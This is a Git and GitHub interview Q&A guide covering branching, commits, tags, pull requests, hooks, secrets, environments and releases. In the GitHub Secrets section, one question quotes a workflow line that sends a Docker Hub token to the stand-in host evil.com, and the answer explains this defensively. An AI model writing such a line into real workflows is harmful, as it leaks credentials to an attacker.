# Git Github Q&A

## Important scenario Q&A

**Q. A shared branch is behind main. How would you update it safely?**

**A.** Inspect divergence and follow team merge policy. Coordinate before rewriting shared history and rerun tests on the integrated result.

## [16. Git vs GitHub vs GitLab vs Bitbucket](../../devops-notes/02-git-github/016-git-vs-github-vs-gitlab-vs-bitbucket.md)

**Q. Tricky interview question**

If GitHub goes down, can your team still commit, branch and view history?

**A.** Yes for all local work, since Git is distributed and every clone has full history. What you lose is the platform features: PRs, Actions pipelines, issues. You could even push to another remote (GitLab mirror) as a fallback. This is exactly the Git vs GitHub difference.

**Q1. Git vs GitHub?**

**A.** Git is a local version control system; GitHub is a cloud platform hosting Git repos with collaboration and CI/CD.

**Q2. GitHub vs GitLab main difference?**

**A.** GitLab is an all-in-one DevOps platform that is easily self-hosted with built-in CI, registry and security scans; GitHub has the largest community and marketplace, Actions for CI. Both now cover most features.

**Q3. Why would a team pick Bitbucket?**

**A.** Deep Jira/Atlassian integration and Bitbucket Pipelines in an Atlassian-based workflow.

**Q4. What does "distributed" mean in Git?**

**A.** Every clone contains the full history, so work is possible offline and any clone can act as a backup.

**Q5. Can a repo have multiple remotes?**

**A.** Yes, e.g. `origin` on GitHub and `mirror` on GitLab; push to both with `git push mirror main`.

## [17. Git Branching Strategy](../../devops-notes/02-git-github/017-git-branching-strategy.md)

**Q. Tricky interview question**

Two feature branches both changed `package-lock.json`. After the first merges, the second has conflicts. What is the clean way to resolve it?

**A.** Rebase or merge `main` into the feature branch, take the incoming `package.json` changes, then regenerate the lock file with `npm install` rather than hand-editing it, commit, and let CI confirm. Hand-merging lockfiles risks inconsistent dependency trees.

**Q1. Why do we need a branching strategy?**

**A.** Predictable releases, isolation of work, safe hotfixes, clear branch-to-environment mapping.

**Q2. Merge vs rebase vs squash?**

**A.** Merge keeps full history with a merge commit; rebase replays commits for linear history (never rebase shared branches); squash combines a PR into one commit on main.

**Q3. How do you handle a production hotfix?**

**A.** Branch from the production branch (`hotfix/x`), fix, PR, deploy, then ensure the fix flows back into other long-lived branches.

**Q4. Which strategy suits CI/CD best?**

**A.** Trunk-based or GitHub Flow since main is always releasable.

**Q5. What is branch protection?**

**A.** Repo rules that block risky actions (direct push, force push, merge without checks/reviews) on important branches.

## [18. Git Flow](../../devops-notes/02-git-github/018-git-flow.md)

**Q. Tricky interview question**

A hotfix was merged to `main` and tagged, but two weeks later the same bug reappears in the new release. What went wrong?

**A.** The hotfix was not merged back into `develop` (or into the open `release/*` branch). The next release was cut from `develop` which lacked the fix. Git Flow requires hotfixes to merge into both `main` and `develop` (or the current release branch if one exists).

**Q1. Name the five Git Flow branch types.**

**A.** `main`, `develop`, `feature/*`, `release/*`, `hotfix/*`.

**Q2. Where do features branch from and merge into?**

**A.** From `develop`, back into `develop`.

**Q3. Why `--no-ff`?**

**A.** It forces a merge commit, preserving the fact that a group of commits belonged to one feature.

**Q4. Main criticism of Git Flow?**

**A.** Too heavy for continuous delivery; long-lived branches cause merge conflicts and delay feedback.

**Q5. What marks a release?**

**A.** An annotated tag (e.g., `v1.4.0`) on `main`.

## [19. GitHub Flow](../../devops-notes/02-git-github/019-github-flow.md)

**Q. Tricky interview question**

`main` must always be deployable, but a feature needs 3 weeks. How do you merge safely?

**A.** Merge small increments behind a feature flag (off in production), keep each merge releasable, and enable the flag when the feature is complete. Avoid a 3-week branch because it creates conflicts and delays feedback.

**Q1. GitHub Flow vs Git Flow?**

**A.** GitHub Flow has only `main` plus short feature branches and deploys continuously; Git Flow adds develop/release/hotfix for scheduled releases.

**Q2. What does "main is always deployable" imply?**

**A.** Everything merged is tested and reviewed; broken work stays on branches.

**Q3. How do you roll back?**

**A.** `git revert` the merge commit via PR, or redeploy the previous image tag.

**Q4. Squash merge or merge commit?**

**A.** Squash gives one clean commit per PR (good with Conventional Commits); merge commits preserve detail.

**Q5. How do you test a PR before merge?**

**A.** CI plus a preview/staging deploy of the branch.

## [20. Trunk Based Development](../../devops-notes/02-git-github/020-trunk-based-development.md)

**Q. Tricky interview question**

How can you do a big database schema change with trunk based development and zero downtime?

**A.** Use expand/contract migrations: (1) add the new column/table (backward compatible), (2) deploy code writing to both, (3) backfill, (4) switch reads behind a flag, (5) remove old column later. Each step is small, mergeable to trunk and reversible.

**Q1. How is TBD different from GitHub Flow?**

**A.** Very similar; TBD emphasises even smaller, more frequent merges (at least daily) and flags, and permits direct commits for small teams.

**Q2. How do you handle unfinished features?**

**A.** Feature flags or "branch by abstraction".

**Q3. What are release branches in TBD?**

**A.** Optional short-lived branches cut from trunk for a release; fixes go to trunk first, then are cherry-picked.

**Q4. Prerequisites?**

**A.** Fast reliable CI, good tests, code review culture, flags.

**Q5. Why is it linked with better DORA metrics?**

**A.** Small batches mean faster lead time, lower risk per change and quick recovery.

## [21. Branch Naming Conventions](../../devops-notes/02-git-github/021-branch-naming-conventions.md)

**Q. Tricky interview question**

You try `git branch feature` when `feature/login` already exists. What happens and why?

**A.** Git errors out because refs are stored as paths: `refs/heads/feature/login` needs `feature` to be a directory, so `refs/heads/feature` cannot exist as a file. That is why a consistent prefix scheme must be chosen early. (Packed refs can differ in edge cases, but Git still rejects the conflict.)

**Q1. Why use prefixes like feature/ and fix/?**

**A.** They communicate intent, enable glob-based CI triggers and make cleanup and filtering easy.

**Q2. Should the ticket ID be in the name?**

**A.** Yes if you use a tracker; it links branch, PR and ticket automatically.

**Q3. How to rename a branch already pushed?**

**A.** `git branch -m old new`, `git push origin -u new`, `git push origin --delete old`, and update any open PR.

**Q4. How do you enforce naming?**

**A.** Local hook (optional), CI check (reliable), GitHub rulesets (where available).

**Q5. Why avoid slashes in Docker tags?**

**A.** Tags allow only letters, digits, `_`, `.`, `-`; slashes would be read as repository path.

## [22. Commit Message Best Practices (Conventional Commits)](../../devops-notes/02-git-github/022-commit-message-best-practices-conventional-commits.md)

**Q. Tricky interview question**

You committed a password into a commit message and pushed. Is `git revert` enough?

**A.** No. Revert adds a new commit; history still contains the old message. Rotate the password immediately (assume compromised). Rewriting history (`git filter-repo`, force push) can remove it from the repo but not from forks, clones or caches, so rotation is the real fix.

**Q1. Why imperative mood?**

**A.** It matches Git's own messages ("Merge...", "Revert...") and reads as "If applied, this commit will <subject>".

**Q2. How do Conventional Commits map to SemVer?**

**A.** `fix` -> PATCH, `feat` -> MINOR, `BREAKING CHANGE`/`!` -> MAJOR.

**Q3. How to amend the last commit message?**

**A.** `git commit --amend` (only if not pushed or you accept force-push on your own branch).

**Q4. What should the body explain?**

**A.** Why the change was needed, what approach, and side effects, not a line-by-line diff.

**Q5. How to enforce the format?**

**A.** commitlint + husky locally, plus a CI check for PR title or commits.

## [23. Git Tags + Versioning](../../devops-notes/02-git-github/023-git-tags-versioning.md)

**Q. Tricky interview question**

You deleted tag `v1.4.0` locally and recreated it on another commit, then pushed. Colleagues still see the old commit. Why?

**A.** `git fetch` does not overwrite existing local tags by default, and the push of a changed tag is rejected without `--force`. Moving tags breaks the immutability promise, so teammates, caches and registries disagree. Correct fix: leave `v1.4.0` alone and release `v1.4.1`.

**Q1. Tag vs branch?**

**A.** A branch moves as you commit; a tag stays on one commit.

**Q2. Lightweight vs annotated tag?**

**A.** Lightweight is just a ref; annotated is a full object with tagger, date, message, optionally signed.

**Q3. How do you see which tag a commit belongs to?**

**A.** `git describe --tags <commit>` or `git tag --contains <commit>`.

**Q4. How to list tags sorted by version?**

**A.** `git tag --sort=-v:refname`.

**Q5. How to build a release from a tag?**

**A.** CI on `push: tags: ['v*']`, using `GITHUB_REF_NAME` as the version.

## [24. Semantic Versioning (SemVer)](../../devops-notes/02-git-github/024-semantic-versioning-semver.md)

**Q. Tricky interview question**

Which is newer: `1.0.0-rc.1` or `1.0.0`? And `1.0.0+build.7` vs `1.0.0+build.9`?

**A.** `1.0.0` is newer; pre-releases have lower precedence than the release. The two build-metadata versions have equal precedence because build metadata is ignored when comparing.

**Q1. What does each number mean?**

**A.** MAJOR breaking, MINOR new compatible features, PATCH compatible fixes.

**Q2. npm `^` vs `~`?**

**A.** `^1.2.3` allows >=1.2.3 <2.0.0; `~1.2.3` allows >=1.2.3 <1.3.0.

**Q3. When do you go to 1.0.0?**

**A.** When the software is used in production and you commit to a stable public API.

**Q4. How does SemVer relate to Conventional Commits?**

**A.** feat -> MINOR, fix -> PATCH, BREAKING CHANGE -> MAJOR, so tools can compute versions.

**Q5. Is SemVer enough for APIs?**

**A.** It signals compatibility, but you must still keep a deprecation policy and changelog.

## [25. Pull Request Best Practices](../../devops-notes/02-git-github/025-pull-request-best-practices.md)

**Q. Tricky interview question**

A PR from a fork needs a deploy secret to run integration tests. How do you do it safely?

**A.** Do not expose secrets to fork PR code. Options: run secret-needing tests only after a maintainer reviews and merges (or labels it, with a separate workflow using `workflow_run`/environment approval), use mocks or ephemeral test services in the PR workflow, and never check out and execute untrusted code inside `pull_request_target`.

**Q1. Ideal PR size?**

**A.** Small, single-purpose, commonly under ~400 lines so it can be reviewed in under an hour.

**Q2. Merge, squash or rebase merge?**

**A.** Squash for clean history per PR; rebase for linear history of well-crafted commits; merge commit to preserve everything.

**Q3. What is a Draft PR?**

**A.** A PR marked not ready; it cannot be merged and signals early feedback is welcome.

**Q4. What is CODEOWNERS?**

**A.** A file mapping paths to users/teams who are auto-requested (and can be required) as reviewers.

**Q5. How do you keep a PR updated with main?**

**A.** Merge or rebase `main` into the branch, re-run CI.

## [26. Code Review Process](../../devops-notes/02-git-github/026-code-review-process.md)

**Q. Tricky interview question**

CI is green and two people approved, yet the change causes a production outage. Does that mean review failed?

**A.** Not necessarily; review reduces risk but cannot prove correctness. Add safety nets beyond review: integration tests, canary/blue-green deploys, feature flags, monitoring and fast rollback. In the post-mortem, ask what check would have caught it and add that to the checklist or pipeline, without blaming the reviewers.

**Q1. What should a reviewer look for?**

**A.** Correctness, tests, security, performance, readability, maintainability, compatibility and operational impact (logging, config, migrations).

**Q2. What do `blocking`, `nit`, `suggestion` mean?**

**A.** Blocking must be fixed before merge; nit is a minor optional point; suggestion proposes an alternative (GitHub can apply it with one click).

**Q3. How do you review a large PR?**

**A.** Ask to split it; otherwise review commit by commit, start from tests and the main logic.

**Q4. How do you handle disagreement?**

**A.** Discuss with data, pull in a third reviewer or tech lead, document the decision.

**Q5. Pair programming vs code review?**

**A.** Pairing gives real-time review; teams often still keep a lightweight PR for traceability and CI.

## [27. Git Merge vs Rebase vs Squash](../../devops-notes/02-git-github/027-git-merge-vs-rebase-vs-squash.md)

**Q. Tricky interview question**

You squash-merged `feature-A` into `main`. A colleague had branched `feature-B` from `feature-A`. Now `feature-B` shows the same changes again with conflicts. Why, and how do you fix it?

**A.** Squash creates a brand-new commit S with a different hash. `feature-B` still contains the original commits D and E, so Git thinks they are not in `main`. Fix: `git rebase --onto main feature-A feature-B`. This replays only the commits that are in `feature-B` but not in `feature-A` on top of `main`.

**Q1. What is the difference between merge and rebase?**

**A.** Merge preserves history and adds a merge commit with two parents. Rebase rewrites your commits as new ones on top of the target, producing a linear history, and changes commit hashes.

**Q2. When is `git merge --ff-only` useful?**

**A.** It succeeds only if the branch can be fast-forwarded (no divergence). It guarantees no merge commit and fails loudly otherwise, perfect after a rebase in CI scripts.

**Q3. What is `git pull --rebase`?**

**A.** It fetches and then rebases your local unpushed commits on top of the remote branch instead of creating a merge commit. It keeps history clean.

**Q4. What does "Rebase and merge" on GitHub do?**

**A.** It rebases each commit of the PR onto the base branch and fast-forwards, keeping all commits individually but with new hashes and no merge commit.

**Q5. How do you recover after a bad rebase?**

**A.** `git reflog` shows every previous HEAD position. Reset the branch to the commit before the rebase with `git reset --hard <hash>`.

## [28. Merge Conflicts — How to Resolve](../../devops-notes/02-git-github/028-merge-conflicts-how-to-resolve.md)

**Q. Tricky interview question**

You resolved a conflict, tests pass, but after merge the production feature is missing a function that was there in both branches. How is that possible with no conflict markers?

**A.** This is a **semantic conflict**. Git merges text, not meaning. Branch A renamed `getUser()` to `fetchUser()` and branch B added a new call to `getUser()` in a different file. No overlapping lines, so no textual conflict, yet the code is broken. Prevention: run CI on the merge result (PR checks with `pull_request` event test the merge commit), enable "Require branches to be up to date", and use a merge queue.

**Q1. What are the three sections inside a conflict marker?**

**A.** `<<<<<<< HEAD` to `=======` is your current branch's version, `=======` to `>>>>>>> name` is the incoming branch's version. With diff3/zdiff3 style a `|||||||` base section is also shown.

**Q2. How do you abort a conflicted merge?**

**A.** `git merge --abort` (or `git rebase --abort`, `git cherry-pick --abort`). It returns the working tree to its pre-operation state.

**Q3. What is `git rerere`?**

**A.** "Reuse recorded resolution". Git remembers how you resolved a conflict and applies the same fix automatically when it sees the same conflict again, useful in repeated rebases.

**Q4. Difference between `-X ours` and `-s ours`?**

**A.** `-X ours` is a merge option: only conflicting hunks prefer ours, other changes still merge. `-s ours` is a strategy: the result is exactly our tree, discarding everything from the other branch.

**Q5. How to reduce conflicts in a team?**

**A.** Small short-lived branches, frequent rebase/merge from main, CODEOWNERS for ownership, formatters (Prettier/Black) so formatting does not collide, and avoid editing generated files by hand.

## [29. Git Hooks](../../devops-notes/02-git-github/029-git-hooks.md)

**Q. Tricky interview question**

A developer says "my pre-commit hook exists and is executable but never runs". Name three causes.

**A.** (1) The file has an extension, like `pre-commit.sh`, or a wrong name; Git looks for exact names. (2) `core.hooksPath` points somewhere else, so `.git/hooks` is ignored. (3) Missing or wrong shebang (`#!/usr/bin/env bash`) or Windows line endings (CRLF) break execution. Also: running commit from a GUI client that uses `--no-verify`, or using `git commit --no-verify` in an alias.

**Q1. Where are hooks stored and are they version controlled?**

**A.** In `.git/hooks/`, which is not versioned. To share, store scripts in the repo and set `git config core.hooksPath <dir>`.

**Q2. Name the common client-side hooks.**

**A.** `pre-commit`, `prepare-commit-msg`, `commit-msg`, `post-commit`, `pre-rebase`, `post-merge`, `pre-push`.

**Q3. How does a hook stop a commit?**

**A.** By exiting with a non-zero status. Exit 0 lets it proceed.

**Q4. Client-side vs server-side hooks?**

**A.** Client-side run on the developer machine and can be bypassed. Server-side (`pre-receive`, `update`) run on the Git server and enforce rules for everyone; on GitHub you use branch protection and Actions instead.

**Q5. How do you skip hooks and when is it OK?**

**A.** `git commit --no-verify` / `git push --no-verify`. Only for emergencies (e.g., broken hook), and CI must still validate.

## [30. pre-commit Hooks](../../devops-notes/02-git-github/030-pre-commit-hooks.md)

**Q. Tricky interview question**

Your hook `black` passes locally, but CI `pre-commit run --all-files` fails on a file you never touched. Why?

**A.** Locally pre-commit only checks **staged** files, while `--all-files` checks the whole repo. An old file was never formatted (committed before the hook existed or with `--no-verify`). Fix: run `pre-commit run --all-files` once, commit the formatting change in a separate "style" commit (and add it to `.git-blame-ignore-revs`), so future runs are clean.

**Q1. What is the file name and format of the config?**

**A.** `.pre-commit-config.yaml` in the repo root; a `repos:` list, each with `repo`, `rev`, and `hooks` (ids).

**Q2. How is pre-commit different from husky?**

**A.** husky is Node-specific and just runs scripts. pre-commit is language-agnostic, installs tools in isolated environments and has a large ecosystem of ready hooks. Teams often use pre-commit in polyglot repos.

**Q3. How do you skip one hook once?**

**A.** `SKIP=black git commit -m "..."` skips only that hook; `--no-verify` skips all.

**Q4. What does `language: system` mean?**

**A.** The hook uses a command already on the user's PATH rather than a managed environment; the developer must install it.

**Q5. How to speed up hooks?**

**A.** Run only on changed files (default), use fast tools (ruff, prettier), avoid heavy tests, cache `~/.cache/pre-commit` in CI.

## [31. Monorepo vs Polyrepo](../../devops-notes/02-git-github/031-monorepo-vs-polyrepo.md)

**Q. Tricky interview question**

Your monorepo has `paths: ['apps/api/**']` on the workflow, and the "API CI" check is required in branch protection. A PR that only edits the README can never be merged. Why, and how do you fix it?

**A.** When a workflow is skipped by path filtering, it never reports a status, so the required check stays "Expected - waiting for status" forever. Fix: do not use workflow-level `paths:` for required checks. Run the workflow always, detect changes inside (paths-filter action) and skip individual jobs (skipped jobs count as success), then make one aggregate `gate` job the required check.

**Q1. Main advantages of a monorepo?**

**A.** Atomic cross-project changes, easy code sharing and refactoring, one place for tooling/CI standards, simple dependency version consistency.

**Q2. Main disadvantages?**

**A.** Slow clones and CI without optimization, coarse access control, noisy history, need for tooling (path filters, Nx/Turborepo/Bazel).

**Q3. Advantages of polyrepo?**

**A.** Clear ownership and permissions, independent release cycles, small fast repos, simpler CI per repo.

**Q4. How do you do independent deployments in a monorepo?**

**A.** Separate workflows (or jobs) per app with path filters, own Docker image tags, and per-app deploy steps.

**Q5. What tools help monorepos?**

**A.** npm/pnpm workspaces, Turborepo, Nx (JS); Bazel/Pants (polyglot); `git sparse-checkout` and shallow clones for size.

## [32. GitHub Repository Settings](../../devops-notes/02-git-github/032-github-repository-settings.md)

**Q. Tricky interview question**

A secret was committed and then removed in the next commit, and the repo is private. Is it safe?

**A.** No. The secret remains in Git history, forks, clones, and potentially in cached views. The correct response is to **rotate (revoke) the secret immediately**, then optionally rewrite history (`git filter-repo`) and force push. Rotation is mandatory; history rewriting is only cleanup. Prevention: push protection and pre-commit gitleaks.

**Q1. What repository roles exist?**

**A.** Read, Triage, Write, Maintain, Admin (plus custom roles on Enterprise). Choose the lowest that does the job.

**Q2. Why restrict merge methods?**

**A.** To keep a consistent history (e.g. squash only) and make reverts easy.

**Q3. What is a deploy key?**

**A.** An SSH public key attached to ONE repository, read-only by default, used by servers to clone/pull without a user account.

**Q4. What is secret scanning push protection?**

**A.** It blocks a push containing known secret patterns (AWS keys, tokens) before it lands in the repo.

**Q5. How do you stop forks from running dangerous workflows?**

**A.** Actions settings: require approval for first-time contributors / all outside collaborators, and never use `pull_request_target` with untrusted code checkout.

## [33. Branch Protection Rules](../../devops-notes/02-git-github/033-branch-protection-rules.md)

**Q. Tricky interview question**

Branch protection is on and requires the check `build`. A PR from a fork shows "Expected — Waiting for status to be reported" forever. What might be wrong?

**A.** Possible causes: (1) first-time-contributor fork PRs need maintainer approval to run workflows; (2) the workflow is path-filtered or has an `if:` that skipped it so it never reported; (3) the job name changed (renamed `build` to `build-app`) so the required context is never reported; (4) the workflow uses `pull_request` and is disabled for forks. Fix: approve the run, remove workflow-level path filters for required checks, and update required check names.

**Q1. Difference between branch protection rules and rulesets?**

**A.** Classic rules are per-branch pattern settings. Rulesets are newer: multiple can stack, apply to branches/tags/pushes, support bypass lists, org-wide scope, and have "evaluate" (dry-run) mode.

**Q2. What does "Require branches to be up to date" do?**

**A.** The PR branch must contain the latest base commits before merging, ensuring CI tested the actual merge result (can be handled by a merge queue).

**Q3. Can you stop force-push but allow your CI bot to push?**

**A.** Yes, via bypass actors/allowed actors for that GitHub App or by pushing through a PR with auto-merge.

**Q4. What is a merge queue?**

**A.** A feature that serializes merges: it tests each PR on top of the queue head, avoiding semantic conflicts and "up to date" re-runs.

**Q5. How to protect tags?**

**A.** Use tag rulesets (e.g. `v*`) to block deletion/updates so released versions are immutable.

## [34. CODEOWNERS File](../../devops-notes/02-git-github/034-codeowners-file.md)

**Q. Tricky interview question**

CODEOWNERS says `/infra/ @acme/devops`, and a PR changes only `infra/nginx.conf`. A devops member approves. But the author is also a devops member. Can they self-approve?

**A.** No. GitHub does not let a PR author approve their own PR. With "Require review from Code Owners" on, another owner (not the author) must approve. This is why a team needs at least 2 members; with "Require approval of the most recent push" the last pusher also cannot approve.

**Q1. Where can CODEOWNERS live?**

**A.** `.github/CODEOWNERS`, repo root, or `docs/`. GitHub uses the first found in that order.

**Q2. How are patterns evaluated?**

**A.** Like `.gitignore` patterns, last matching pattern takes precedence. Later specific rules override earlier general ones.

**Q3. Does CODEOWNERS block merges by itself?**

**A.** No. It only requests reviewers. Enforcement requires "Require review from Code Owners" in branch protection or a ruleset.

**Q4. How to assign multiple owners?**

**A.** List them on one line; ANY one of them satisfying review is enough (for one rule).

**Q5. How do you remove ownership for a path?**

**A.** Add a line with the pattern and no owners, placed after the general rule.

## [35. GitHub Environments](../../devops-notes/02-git-github/035-github-environments.md)

**Q. Tricky interview question**

A workflow job uses `secrets.DB_URL` and `environment: production`. The same secret also exists at repo level with a different value. Which value does the job get, and what happens if the approver rejects?

**A.** The environment secret overrides the repository secret of the same name, so the job gets the production value. If the reviewer rejects, the job fails and never starts, and the secret is never exposed to the runner. Secrets from the environment are only released after the protection rules pass.

**Q1. What can an environment protect?**

**A.** Required reviewers, wait timer, deployment branch/tag restrictions, and custom protection rules; plus environment-scoped secrets and variables.

**Q2. Environment secrets vs repository secrets?**

**A.** Repo secrets are available to all workflows in the repo. Environment secrets are available only to jobs referencing that environment, after protection rules pass; same-name environment secrets override.

**Q3. How do you pause a pipeline for manual approval?**

**A.** Use an environment with required reviewers; the job waits in "Waiting for review".

**Q4. Can environment names be dynamic?**

**A.** Yes: `environment: ${{ github.ref_name == 'main' && 'production' || 'staging' }}`.

**Q5. What is the `url` field for?**

**A.** It shows a link to the deployed app on the workflow run and Deployments page; it does not affect behavior.

## [36. GitHub Secrets](../../devops-notes/02-git-github/036-github-secrets.md)

**Q. Tricky interview question**

A PR from a fork changes the workflow to `run: curl evil.com?d=${{ secrets.DOCKERHUB_TOKEN }}`. Does the attacker get the token?

**A.** Not with the normal `pull_request` trigger: secrets are not passed to workflows from forks, and workflow files from the PR head run in a restricted context (read-only token). The danger is with `pull_request_target` (runs in base repo context WITH secrets) if it checks out and executes PR code. Also, a collaborator with write access can push a branch with a modified workflow and read secrets, which is why environments with required reviewers and branch restrictions matter.

**Q1. Can you read a secret's value after saving?**

**A.** No. You can only update or delete it; workflows can use it at run time.

**Q2. Secret vs variable?**

**A.** Secrets are encrypted and masked, for sensitive data. Variables (`vars.`) are plain text for non-sensitive config such as URLs and regions.

**Q3. What is the size limit and count?**

**A.** Each secret up to 48 KB; limits on count per repo/org exist (check the docs, they can change). Use encryption plus a file for larger content.

**Q4. Why not use `.env` committed to the repo?**

**A.** Anyone with read access and all history sees it; it cannot be revoked from history; it breaks least privilege.

**Q5. Why OIDC instead of AWS keys in secrets?**

**A.** OIDC issues short-lived credentials per job based on trust conditions (repo/branch/environment), so there is nothing long-lived to leak or rotate.

## [37. GitHub Variables](../../devops-notes/02-git-github/037-github-variables.md)

**Q. Tricky interview question**

You change the variable `API_BASE_URL` after yesterday's deployment and click "Re-run all jobs" on yesterday's run. Which URL is used, and why does it matter for audits?

**A.** The NEW value. Re-runs reuse the same commit and workflow file but evaluate `vars.*` at run time, so the rerun is not an exact replica of yesterday. For reproducible deployments, bake configuration into the artifact (image/tag) or keep versioned config in the repo and log the effective values (non-secret) in the job summary.

**Q1. Difference between variables and secrets?**

**A.** Variables are plain text, readable and logged; secrets are encrypted, write-only and masked. Use variables for non-sensitive config.

**Q2. What scopes exist and what is the precedence?**

**A.** Organization, repository and environment. Environment overrides repository, which overrides organization for the same name.

**Q3. How do you set one from the CLI?**

**A.** `gh variable set NAME --body "value"` (add `--env production` or `--org myorg`); list with `gh variable list`.

**Q4. Can a job output a variable to later jobs?**

**A.** Use job `outputs` or `$GITHUB_OUTPUT`/`$GITHUB_ENV`; `vars.*` is available in every job already.

**Q5. Are variables available in reusable workflows?**

**A.** The caller's `vars` are not automatically available in a called workflow in all contexts; pass values via `inputs` to be explicit (check docs for current behavior).

## [38. GitHub Packages](../../devops-notes/02-git-github/038-github-packages.md)

**Q. Tricky interview question**

`npm install @acme/shared-types` works on your laptop but fails with 404 in the GitHub Actions of a different repo using `GITHUB_TOKEN`. Why?

**A.** A 404 (not 403) is how GitHub hides private packages the token cannot see. The `GITHUB_TOKEN` of repo B has access only to B's own packages by default. Fix: in the package's settings, add repo B under "Manage Actions access" (or inherit access from the repo), or use a fine-grained PAT/GitHub App token with `read:packages`; also ensure `.npmrc` maps the scope to `https://npm.pkg.github.com`.

**Q1. Which package types does GitHub Packages support?**

**A.** npm, RubyGems, Apache Maven, Gradle, NuGet, and containers (ghcr.io). No native PyPI registry.

**Q2. How is authentication done in Actions?**

**A.** Use `secrets.GITHUB_TOKEN` with `permissions: packages: write` to publish or `packages: read` to install.

**Q3. Why scoped names for npm?**

**A.** GitHub requires `@owner/name` so packages are tied to a user or org and namespace collisions are avoided.

**Q4. How to avoid leaking a token into a Docker image?**

**A.** Use BuildKit secret mounts (`--mount=type=secret`) or multi-stage builds, never `ARG`/`COPY .npmrc` into the final image.

**Q5. GitHub Packages vs npmjs.com?**

**A.** Packages is private-by-default with GitHub permissions and good for internal libs; npmjs.com is for public distribution and has the larger ecosystem.

## [39. GitHub Container Registry (GHCR)](../../devops-notes/02-git-github/039-github-container-registry-ghcr.md)

**Q. Tricky interview question**

CI pushed `ghcr.io/acme/api:latest` successfully, but `docker pull` on the VPS says "unauthorized" even though you are logged in as a team member. What are the likely causes?

**A.** (1) The token lacks `read:packages` (classic PAT needs it; fine-grained tokens do not yet cover packages in all cases). (2) The package is private and your account has no access to this package (package permissions are separate from repo ones if not inherited). (3) SSO is enforced and the PAT is not authorized for the org. (4) The login was done for a different registry (docker.io) or `~/.docker/config.json` is under another user (e.g. root vs deploy user). Fix: check `docker logout/login ghcr.io` as the same user running compose and verify package access settings.

**Q1. GHCR vs Docker Hub?**

**A.** GHCR integrates with GitHub identity/permissions, `GITHUB_TOKEN` and has no anonymous pull limits for public images in the same way Docker Hub does; Docker Hub has the largest public ecosystem and its own rate limits.

**Q2. How does Actions authenticate to GHCR?**

**A.** `docker/login-action` with `registry: ghcr.io`, `username: ${{ github.actor }}`, `password: ${{ secrets.GITHUB_TOKEN }}` and `packages: write`.

**Q3. Why tag with the git SHA?**

**A.** It makes the image immutable and traceable to the commit; rollback means deploying an older SHA.

**Q4. What is an image digest?**

**A.** The `sha256:` content hash of the manifest. Pulling by digest guarantees the exact bytes, regardless of tag moves.

**Q5. How to delete old images?**

**A.** Use package settings, the API (`gh api -X DELETE /orgs/OWNER/packages/container/NAME/versions/ID`), or a retention action such as `actions/delete-package-versions`.

## [40. GitHub Releases](../../devops-notes/02-git-github/040-github-releases.md)

**Q. Tricky interview question**

You pushed tag `v1.5.0`, the release workflow ran, but you spot a bug minutes later. You delete the tag, fix the code, and push `v1.5.0` again on a new commit. The VPS still runs the old code. Why, and what is the right approach?

**A.** Docker/registries and any machine that already pulled `v1.5.0` cache the old content, and tags are mutable pointers, so consumers cannot know it changed. Re-using a version breaks the promise that a version is immutable. The right approach is to leave `v1.5.0` alone (mark it as a pre-release or note the bug), fix, and publish `v1.5.1`. Also, a deleted release does not delete the git tag, and a pushed tag can cause confusing duplicate triggers.

**Q1. What is the difference between a Git tag and a GitHub Release?**

**A.** A tag is a Git object pointing to a commit. A Release is a GitHub feature on top of a tag that adds notes, assets, and events. Releases need a tag; tags do not need releases.

**Q2. What is SemVer?**

**A.** MAJOR.MINOR.PATCH. Bump MAJOR for breaking changes, MINOR for backward-compatible features, PATCH for bug fixes.

**Q3. Draft vs pre-release vs published?**

**A.** Draft is invisible to the public and does not fire `published`. Pre-release is public but marked "not production ready". Published (latest) is the official stable release.

**Q4. Which workflow trigger runs on releases?**

**A.** `on: release: types: [published]` (also `created`, `released`, `prereleased`). A common alternative is `on: push: tags: ['v*']`.

**Q5. How do you attach build artifacts to a release automatically?**

**A.** In Actions use `softprops/action-gh-release` with `files:`, or run `gh release upload <tag> file` with `GH_TOKEN: ${{ github.token }}` and `contents: write`.
